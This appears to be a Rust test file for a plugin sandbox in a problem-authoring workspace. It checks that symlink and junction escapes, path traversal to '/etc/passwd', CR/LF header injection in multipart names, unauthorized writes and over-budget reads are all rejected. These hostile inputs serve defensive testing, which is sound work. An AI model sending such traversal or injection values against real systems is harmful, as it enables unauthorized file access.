        r#"pack_id = "pack-1"
name = "Pack 1"
version = "0.1.0"
license = "MIT"
docs_dir = ".git/docs"
"#,
    )
    .unwrap();
    junction::create(outside.path(), pack_dir_3.join(".git")).unwrap();
    let err_escape = crate::load_knowledge_pack_from_dir(kp_root_3.path(), &manifest).unwrap_err();
    assert!(
        matches!(err_escape, PluginError::SymlinkEscape(_)),
        "expected SymlinkEscape for docs_dir escaping pack dir via junction parent, got {err_escape:?}"
    );
}

#[cfg(windows)]
#[test]
fn windows_ntfs_junction_rejected_by_read_plugin_text_file_safe() {
    let root = tempfile::tempdir().unwrap();
    let outside = tempfile::tempdir().unwrap();
    std::fs::write(outside.path().join("secret.toml"), "secret = true\n").unwrap();

    // 1. Out-of-tree NTFS junction parent directory.
    junction::create(outside.path(), root.path().join("ext_dir")).unwrap();
    let err_ext = crate::safe_fs::read_plugin_text_file_safe(
        root.path(),
        "ext_dir/secret.toml",
        "entry",
        &[".toml"],
        None,
    )
    .unwrap_err();
    assert!(
        matches!(err_ext, PluginError::SymlinkEscape(_)),
        "expected SymlinkEscape for out-of-tree junction in read_plugin_text_file_safe, got {err_ext:?}"
    );

    // 2. Intra-tree NTFS junction parent directory (caught by per-component reparse-point check).
    let inner_target = root.path().join("real_inner");
    std::fs::create_dir_all(&inner_target).unwrap();
    std::fs::write(inner_target.join("ok.toml"), "ok = true\n").unwrap();
    junction::create(&inner_target, root.path().join("inner_junction")).unwrap();

    let err_inner = crate::safe_fs::read_plugin_text_file_safe(
        root.path(),
        "inner_junction/ok.toml",
        "entry",
        &[".toml"],
        None,
    )
    .unwrap_err();
    assert!(
        matches!(err_inner, PluginError::SymlinkEscape(_)),
        "expected SymlinkEscape for intra-tree junction in read_plugin_text_file_safe, got {err_inner:?}"
    );
}

#[test]
fn problem_files_allowlist_traversal_symlink_and_size_caps() {
    use crate::{
        ListProblemFilesOptions, MAX_PROBLEM_FILE_READ_BYTES, ReadProblemFileOptions,
        StorageWorkspaceBridge, WorkspaceReader,
    };
    use base64::Engine as _;

    let ws_dir = tempfile::tempdir().unwrap();
    let ws = xcpc_storage::init_workspace(ws_dir.path()).unwrap();
    ws.create_problem("p1", "Files Demo").unwrap();

    // Allowlisted files
    ws.write("problems/p1/tests/01.in", b"1 2\n").unwrap();
    ws.write("problems/p1/tests/01.ans", b"3\n").unwrap();
    ws.write("problems/p1/solutions/std.cpp", b"int main(){}\n")
        .unwrap();
    ws.write("problems/p1/generators/gen.cpp", b"// gen\n")
        .unwrap();
    ws.write("problems/p1/assets/fig.bin", &[0u8, 1, 2, 255])
        .unwrap();
    ws.write("problems/p1/attachments/note.txt", b"attach")
        .unwrap();
    ws.write("problems/p1/checker.cpp", b"// chk").unwrap();
    ws.write("problems/p1/validator.cpp", b"// val").unwrap();
    ws.write("problems/p1/interactor.cpp", b"// inter").unwrap();

    // Non-allowlisted files
    ws.write("problems/p1/secret.txt", b"nope").unwrap();
    ws.write("problems/p1/.env", b"SECRET=1").unwrap();

    let bridge = StorageWorkspaceBridge::new(ws.clone());
    let all = bridge
        .list_problem_files("p1", &ListProblemFilesOptions::default())
        .unwrap();
    let paths: Vec<&str> = all.iter().map(|e| e.path.as_str()).collect();
    assert!(paths.contains(&"problem.toml"), "paths={paths:?}");
    assert!(paths.contains(&"tests/01.in"), "paths={paths:?}");
    assert!(paths.contains(&"tests/01.ans"), "paths={paths:?}");
    assert!(paths.contains(&"solutions/std.cpp"), "paths={paths:?}");
    assert!(paths.contains(&"generators/gen.cpp"), "paths={paths:?}");
    assert!(paths.contains(&"assets/fig.bin"), "paths={paths:?}");
    assert!(paths.contains(&"attachments/note.txt"), "paths={paths:?}");
    assert!(paths.contains(&"checker.cpp"), "paths={paths:?}");
    assert!(paths.contains(&"validator.cpp"), "paths={paths:?}");
    assert!(paths.contains(&"interactor.cpp"), "paths={paths:?}");
    assert!(!paths.contains(&"statement.md"), "paths={paths:?}");
    assert!(!paths.contains(&"secret.txt"), "paths={paths:?}");
    assert!(!paths.contains(&".env"), "paths={paths:?}");

    // Prefix filter
    let only_tests = bridge
        .list_problem_files(
            "p1",
            &ListProblemFilesOptions {
                prefix: Some("tests".into()),
                ..Default::default()
            },
        )
        .unwrap();
    let test_paths: Vec<&str> = only_tests.iter().map(|e| e.path.as_str()).collect();
    assert_eq!(test_paths, vec!["tests/01.ans", "tests/01.in"]);

    // Read UTF-8 & Base64
    let utf8_file = bridge
        .read_problem_file(
            "p1",
            "tests/01.in",
            &ReadProblemFileOptions {
                encoding: Some("utf8".into()),
            },
        )
        .unwrap()
        .expect("file exists");
    assert_eq!(utf8_file.text.as_deref(), Some("1 2\n"));
    assert!(utf8_file.content_base64.is_none());

    let bin_file = bridge
        .read_problem_file("p1", "assets/fig.bin", &ReadProblemFileOptions::default())
        .unwrap()
        .expect("binary file exists");
    assert_eq!(
        bin_file.content_base64.as_deref(),
        Some(
            base64::engine::general_purpose::STANDARD
                .encode([0u8, 1, 2, 255])
                .as_str()
        )
    );

    // Disallowed path and traversal rejected
    assert!(matches!(
        bridge.read_problem_file("p1", "secret.txt", &ReadProblemFileOptions::default()),
        Err(PluginError::InvalidArgument(_))
    ));
    assert!(matches!(
        bridge.read_problem_file(
            "p1",
            "../p1/tests/01.in",
            &ReadProblemFileOptions::default()
        ),
        Err(PluginError::ZipSlip(_))
    ));
    assert!(matches!(
        bridge.read_problem_file("p1", "/etc/passwd", &ReadProblemFileOptions::default()),
        Err(PluginError::ZipSlip(_))
    ));

    // Oversized file (> 8 MiB) rejected
    let big = vec![b'A'; MAX_PROBLEM_FILE_READ_BYTES as usize + 1];
    ws.write("problems/p1/tests/big.in", &big).unwrap();
    assert!(matches!(
        bridge.read_problem_file("p1", "tests/big.in", &ReadProblemFileOptions::default()),
        Err(PluginError::InvalidPackage(_))
    ));

    // Symlink escape rejected on Unix
    #[cfg(unix)]
    {
        let outside = tempfile::tempdir().unwrap();
        let outside_file = outside.path().join("outside.txt");
        std::fs::write(&outside_file, b"top-secret").unwrap();
        std::os::unix::fs::symlink(&outside_file, ws.root().join("problems/p1/tests/leak.in"))
            .unwrap();
        let listed = bridge
            .list_problem_files(
                "p1",
                &ListProblemFilesOptions {
                    prefix: Some("tests".into()),
                    ..Default::default()
                },
            )
            .unwrap();
        assert!(!listed.iter().any(|e| e.path == "tests/leak.in"));
        let err = bridge
            .read_problem_file("p1", "tests/leak.in", &ReadProblemFileOptions::default())
            .unwrap_err();
        assert!(matches!(err, PluginError::SymlinkEscape(_)), "got {err:?}");
    }

    // Frozen contest snapshot override isolation (must reside inside workspace root)
    let snap_dir = ws.root().join("contests/c1/snapshot/A");
    std::fs::create_dir_all(snap_dir.join("tests")).unwrap();
    std::fs::write(snap_dir.join("tests/01.in"), b"FROZEN\n").unwrap();
    let mut overrides = BTreeMap::new();
    overrides.insert("p1".to_owned(), snap_dir);
    let snap_bridge = StorageWorkspaceBridge::new(ws).with_problem_dir_overrides(overrides);
    let snap_file = snap_bridge
        .read_problem_file(
            "p1",
            "tests/01.in",
            &ReadProblemFileOptions {
                encoding: Some("utf8".into()),
            },
        )
        .unwrap()
        .expect("snapshot file");
    assert_eq!(snap_file.text.as_deref(), Some("FROZEN\n"));
}

#[test]
fn sandbox_problem_files_permission_gating_cumulative_budget_and_exporter_read_only() {
    use crate::{ExportContext, StorageWorkspaceBridge, WorkspaceReader};
    let ws_dir = tempfile::tempdir().unwrap();
    let ws = xcpc_storage::init_workspace(ws_dir.path()).unwrap();
    ws.create_problem("p1", "Budget Demo").unwrap();
    // Create a 7 MiB test file (under 8 MiB per-file limit, 5 reads = 35 MiB > 32 MiB cumulative).
    let chunk = vec![b'X'; 7 * 1024 * 1024];
    ws.write("problems/p1/tests/chunk.in", &chunk).unwrap();
    ws.write("problems/p1/tests/small.in", b"42\n").unwrap();

    let data_dir = tempfile::tempdir().unwrap();
    let mgr = PluginManager::new(data_dir.path());

    // 1. Plugin WITHOUT permissions.workspace_read must be denied
    let no_perm_src = tempfile::tempdir().unwrap();
    std::fs::write(
        no_perm_src.path().join("manifest.toml"),
        r#"
id = "exp-no-read"
name = "No Read Exporter"
version = "0.1.0"
entry = "index.js"
capabilities = ["exporter"]

[[exporters]]
id = "e1"
name = "E1"
extension = ".txt"
"#,
    )
    .unwrap();
    std::fs::write(
        no_perm_src.path().join("index.js"),
        r#"
module.exports = {
  exportPackage(ctx) {
    host.workspace.listProblemFiles(ctx.id);
    return { files: [] };
  }
};
"#,
    )
    .unwrap();
    mgr.install_from_dir(no_perm_src.path()).unwrap();

    let ctx = ExportContext {
        kind: "problem".into(),
        id: "p1".into(),
        title: "Budget Demo".into(),
        metadata: serde_json::json!({}),
        statement_md: None,
        editorial_md: None,
        samples: None,
        pdf_base64: None,
        problems: None,
    };
    let reader: Arc<dyn WorkspaceReader> = Arc::new(StorageWorkspaceBridge::new(ws.clone()));
    let creds: Arc<dyn CredentialStore> = Arc::new(MemoryCredentialStore::default());

    let err = mgr
        .run_exporter(
            "exp-no-read",
            "e1",
            &ctx,
            Some(Arc::clone(&reader)),
            Arc::clone(&creds),
        )
        .unwrap_err();
    assert!(
        matches!(err, PluginError::PermissionDenied { .. }),
        "expected PermissionDenied, got {err:?}"
    );

    // 2. Exporter WITH permissions.workspace_read can read problem files, cannot write, and hits 32 MiB budget
    let ok_src = tempfile::tempdir().unwrap();
    std::fs::write(
        ok_src.path().join("manifest.toml"),
        r#"
id = "exp-read"
name = "Read Exporter"
version = "0.1.0"
entry = "index.js"
capabilities = ["exporter"]

[permissions]
workspace_read = true
workspace_write = true

[[exporters]]
id = "ok"
name = "OK"
extension = ".txt"

[[exporters]]
id = "try-write"
name = "Try Write"
extension = ".txt"

[[exporters]]
id = "over-budget"
name = "Over Budget"
extension = ".txt"
"#,
    )
    .unwrap();
    std::fs::write(
        ok_src.path().join("index.js"),
        r#"
module.exports = {
  exportPackage(ctx, exporterId) {
    if (exporterId === "try-write") {
      host.workspace.createProblem({ id: "pwn", title: "Pwn" });
      return { files: [] };
    }
    if (exporterId === "over-budget") {
      for (let i = 0; i < 5; i++) {
        host.workspace.readProblemFile(ctx.id, "tests/chunk.in");
      }
      return { files: [] };
    }
    const list = host.workspace.listProblemFiles(ctx.id, { prefix: "tests" });
    const small = host.workspace.readProblemFile(ctx.id, "tests/small.in", { encoding: "utf8" });
    return {
      summary: "count=" + list.length,
      files: [{ path: "small.txt", text: small.text }],
    };
  }
};
"#,
    )
    .unwrap();
    mgr.install_from_dir(ok_src.path()).unwrap();
    mgr.trust_plugin("exp-read").unwrap();

    let out = mgr
        .run_exporter(
            "exp-read",
            "ok",
            &ctx,
            Some(Arc::clone(&reader)),
            Arc::clone(&creds),
        )
        .unwrap();
    assert_eq!(out.files[0].text.as_deref(), Some("42\n"));

    // Write must fail even though manifest declared workspace_write = true (run_exporter keeps workspace_writer = None)
    let write_err = mgr
        .run_exporter(
            "exp-read",
            "try-write",
            &ctx,
            Some(Arc::clone(&reader)),
            Arc::clone(&creds),
        )
        .unwrap_err();
    assert!(
        matches!(write_err, PluginError::WorkspaceReadOnly(_)),
        "expected WorkspaceReadOnly for exporter write, got {write_err:?}"
    );

    // 5 * 7 MiB = 35 MiB > 32 MiB cumulative budget
    let budget_err = mgr
        .run_exporter("exp-read", "over-budget", &ctx, Some(reader), creds)
        .unwrap_err();
    assert!(
        matches!(budget_err, PluginError::InvalidPackage(_)),
        "expected InvalidPackage for cumulative budget overflow, got {budget_err:?}"
    );
}

#[test]
fn non_oj_runners_receive_injected_credentials() {
    use crate::{ExportContext, ImportDraft, PluginCommandAction, ToolOutputBlock};
    let data_dir = tempfile::tempdir().unwrap();
    let mgr = PluginManager::new(data_dir.path());

    let plugin_src = tempfile::tempdir().unwrap();
    std::fs::write(
        plugin_src.path().join("manifest.toml"),
        r#"
id = "cred-all"
name = "Cred All"
version = "0.1.0"
entry = "index.js"
capabilities = ["tool", "commands", "importer", "exporter"]

[[credentials]]
key = "api_token"
label = "API Token"
kind = "token"

[[tools]]
id = "t1"
name = "T1"

[[commands]]
id = "c1"
title = "C1"
context = "global"

[[importers]]
id = "i1"
name = "I1"
extensions = [".txt"]

[[exporters]]
id = "e1"
name = "E1"
extension = ".txt"
"#,
    )
    .unwrap();
    std::fs::write(
        plugin_src.path().join("index.js"),
        r#"
module.exports = {
  runTool() {
    const tok = host.credentials.get("api_token");
    let undeclared = "unexpected";
    try {
      host.credentials.get("other_secret");
    } catch (e) {
      undeclared = "denied";
    }
    return { blocks: [{ type: "text", content: tok + "|" + undeclared }] };
  },
  runCommand() {
    return { type: "message", text: "cmd:" + host.credentials.get("api_token") };
  },
  importPackage() {
    return {
      kind: "problem",
      id: "cred-prob",
      title: "imp:" + host.credentials.get("api_token"),
      statement_md: "ok",
      samples: [],
    };
  },
  exportPackage() {
    return {
      summary: "exp:" + host.credentials.get("api_token"),
      files: [{ path: "tok.txt", text: host.credentials.get("api_token") }],
    };
  },
};
"#,
    )
    .unwrap();
    mgr.install_from_dir(plugin_src.path()).unwrap();
    mgr.trust_plugin("cred-all").unwrap();

    let creds = Arc::new(MemoryCredentialStore::default());
    creds.set("cred-all", "api_token", "secret-xyz").unwrap();
    creds
        .set("cred-all", "other_secret", "must-not-leak")
        .unwrap();
    let creds_dyn: Arc<dyn CredentialStore> = creds;

    let tool_res = mgr
        .run_tool_with_writer(
            "cred-all",
            "t1",
            serde_json::json!({}),
            None,
            None,
            Arc::clone(&creds_dyn),
        )
        .unwrap();
    assert_eq!(
        format!("{:?}", tool_res.blocks),
        format!(
            "{:?}",
            vec![ToolOutputBlock::Text {
                title: None,
                content: "secret-xyz|denied".into(),
                monospace: None,
            }]
        )
    );

    let cmd_res = mgr
        .run_command_with_writer(
            "cred-all",
            "c1",
            serde_json::json!({}),
            None,
            None,
            Arc::clone(&creds_dyn),
        )
        .unwrap();
    assert_eq!(
        cmd_res,
        PluginCommandAction::Message {
            text: "cmd:secret-xyz".into()
        }
    );

    let draft = mgr
        .run_importer("cred-all", "i1", &[], Arc::clone(&creds_dyn))
        .unwrap();
    match draft {
        ImportDraft::Problem(p) => assert_eq!(p.title, "imp:secret-xyz"),
        other => panic!("unexpected draft: {other:?}"),
    }

    let export_out = mgr
        .run_exporter(
            "cred-all",
            "e1",
            &ExportContext {
                kind: "problem".into(),
                id: "p1".into(),
                title: "T".into(),
                metadata: serde_json::json!({}),
                statement_md: None,
                editorial_md: None,
                samples: None,
                pdf_base64: None,
                problems: None,
            },
            None,
            creds_dyn,
        )
        .unwrap();
    assert_eq!(export_out.summary.as_deref(), Some("exp:secret-xyz"));
    assert_eq!(export_out.files[0].text.as_deref(), Some("secret-xyz"));
}

#[test]
fn http_binary_and_multipart_encoding_validation_and_redirect_clearing() {
    use crate::http::encode_http_request_body;
    use crate::{
        HttpClient, HttpResponseType, KvStore, MAX_HTTP_UPLOAD_BYTES, MultipartPart, SandboxLimits,
    };
    use base64::Engine as _;
    use std::sync::Mutex;

    // 1. Unit-test encode_http_request_body directly
    let b64_bytes = vec![0u8, 0xff, 0x42, 0x10];
    let b64_str = base64::engine::general_purpose::STANDARD.encode(&b64_bytes);
    let req_bin = HttpRequest {
        url: "https://example.com/upload".into(),
        method: "POST".into(),
        headers: BTreeMap::new(),
        body: None,
        body_base64: Some(b64_str.clone()),
        multipart: None,
        timeout_ms: None,
        response_type: HttpResponseType::Text,
    };
    let (encoded_bin, auto_ct) = encode_http_request_body(&req_bin)
        .unwrap()
        .expect("encoded binary body");
    assert_eq!(encoded_bin.as_slice(), b64_bytes.as_slice());
    assert!(auto_ct.is_none());

    // 2. Multipart RFC 7578 encoding with text + binary file parts
    let req_mp = HttpRequest {
        url: "https://example.com/upload".into(),
        method: "POST".into(),
        headers: BTreeMap::new(),
        body: None,
        body_base64: None,
        multipart: Some(vec![
            MultipartPart {
                name: "meta".into(),
                filename: None,
                content_type: None,
                text: Some("hello".into()),
                content_base64: None,
            },
            MultipartPart {
                name: "file".into(),
                filename: Some("pack\"1.zip".into()),
                content_type: Some("application/zip".into()),
                text: None,
                content_base64: Some(b64_str.clone()),
            },
        ]),
        timeout_ms: None,
        response_type: HttpResponseType::Text,
    };
    let (raw, mp_ct) = encode_http_request_body(&req_mp)
        .unwrap()
        .expect("encoded multipart body");
    let ct = mp_ct.expect("multipart content-type");
    assert!(ct.starts_with("multipart/form-data; boundary="));
    let boundary = ct.strip_prefix("multipart/form-data; boundary=").unwrap();
    let raw_lossy = String::from_utf8_lossy(&raw);
    assert!(raw_lossy.contains(&format!("--{boundary}\r\n")));
    assert!(raw_lossy.contains("Content-Disposition: form-data; name=\"meta\"\r\n\r\nhello\r\n"));
    assert!(raw_lossy.contains(
        "Content-Disposition: form-data; name=\"file\"; filename=\"pack\\\"1.zip\"\r\nContent-Type: application/zip\r\n\r\n"
    ));
    assert!(raw_lossy.ends_with(&format!("--{boundary}--\r\n")));
    assert!(
        raw.windows(b64_bytes.len())
            .any(|w| w == b64_bytes.as_slice())
    );

    // 3. Conflicting body fields rejected
    let req_conflict = HttpRequest {
        body: Some("hi".into()),
        body_base64: Some(b64_str.clone()),
        ..req_bin.clone()
    };
    assert!(matches!(
        encode_http_request_body(&req_conflict),
        Err(PluginError::InvalidArgument(_))
    ));

    // 4. CR/LF in multipart header rejected
    let req_crlf = HttpRequest {
        multipart: Some(vec![MultipartPart {
            name: "bad\r\nX-Injected: 1".into(),
            filename: None,
            content_type: None,
            text: Some("v".into()),
            content_base64: None,
        }]),
        ..req_mp.clone()
    };
    assert!(matches!(
        encode_http_request_body(&req_crlf),
        Err(PluginError::InvalidArgument(_))
    ));

    // 5. Invalid base64 rejected
    let req_bad_b64 = HttpRequest {
        body_base64: Some("!!!not-base64!!!".into()),
        ..req_bin.clone()
    };
    assert!(matches!(
        encode_http_request_body(&req_bad_b64),
        Err(PluginError::InvalidArgument(_))
    ));

    // 6. Oversized payload (> 20 MiB) rejected
    let oversized_b64 = "A".repeat(((MAX_HTTP_UPLOAD_BYTES + 1024) / 3) * 4);
    let req_big = HttpRequest {
        body_base64: Some(oversized_b64),
        ..req_bin.clone()
    };
    assert!(matches!(
        encode_http_request_body(&req_big),
        Err(PluginError::InvalidArgument(_))
    ));

    // 7. Sandbox host.http.fetch with bodyBase64, multipart, and 303 redirect clearing both
    let recorded = Arc::new(Mutex::new(Vec::<HttpRequest>::new()));
    struct RecordingRedirectHttp {
        recorded: Arc<Mutex<Vec<HttpRequest>>>,
    }
    impl HttpClient for RecordingRedirectHttp {
        fn send(&self, req: &HttpRequest) -> Result<HttpResponse> {
            self.recorded.lock().unwrap().push(req.clone());
            if req.url.ends_with("/redirect") {
                Ok(HttpResponse {
                    status: 303,
                    headers: BTreeMap::from([(
                        "location".to_owned(),
                        "https://api.example.com/final".to_owned(),
                    )]),
                    body: String::new(),
                    body_base64: None,
                })
            } else {
                Ok(HttpResponse {
                    status: 200,
                    headers: BTreeMap::new(),
                    body: "ok".into(),
                    body_base64: None,
                })
            }
        }
    }

    let manifest = PluginManifest::from_toml_str(
        r#"
id = "upload-test"
name = "Upload Test"
version = "0.1.0"
entry = "index.js"
capabilities = ["oj_source"]

[permissions]
domains = ["api.example.com"]
"#,
    )
    .unwrap();
    let code = format!(
        r#"
module.exports = {{
  verify() {{
    host.http.fetch({{
      url: "https://api.example.com/redirect",
      method: "POST",
      bodyBase64: "{b64_str}",
    }});
    host.http.fetch({{
      url: "https://api.example.com/redirect",
      method: "POST",
      multipart: [{{ name: "pkg", filename: "p.zip", bodyBase64: "{b64_str}" }}],
    }});
    return {{ ok: true }};
  }}
}};
"#
    );
    let host_ctx = HostContext {
        manifest,
        http_client: Arc::new(RecordingRedirectHttp {
            recorded: Arc::clone(&recorded),
        }),
        credentials: Arc::new(MemoryCredentialStore::default()),
        kv: Arc::new(KvStore::in_memory()),
        workspace: None,
        workspace_writer: None,
        limits: SandboxLimits::default(),
    };
    PluginRuntime::call_function(&code, "verify", &[], &host_ctx).unwrap();

    let calls = recorded.lock().unwrap();
    assert_eq!(calls.len(), 4);
    // Call 0: POST with body_base64; Call 1: redirected GET with cleared body_base64
    assert_eq!(calls[0].method, "POST");
    assert_eq!(calls[0].body_base64.as_deref(), Some(b64_str.as_str()));
    assert_eq!(calls[1].method, "GET");
    assert!(calls[1].body_base64.is_none());
    assert!(calls[1].multipart.is_none());
    // Call 2: POST with multipart; Call 3: redirected GET with cleared multipart
    assert_eq!(calls[2].method, "POST");
    assert!(calls[2].multipart.is_some());
    assert_eq!(calls[3].method, "GET");
    assert!(calls[3].body_base64.is_none());
    assert!(calls[3].multipart.is_none());
}
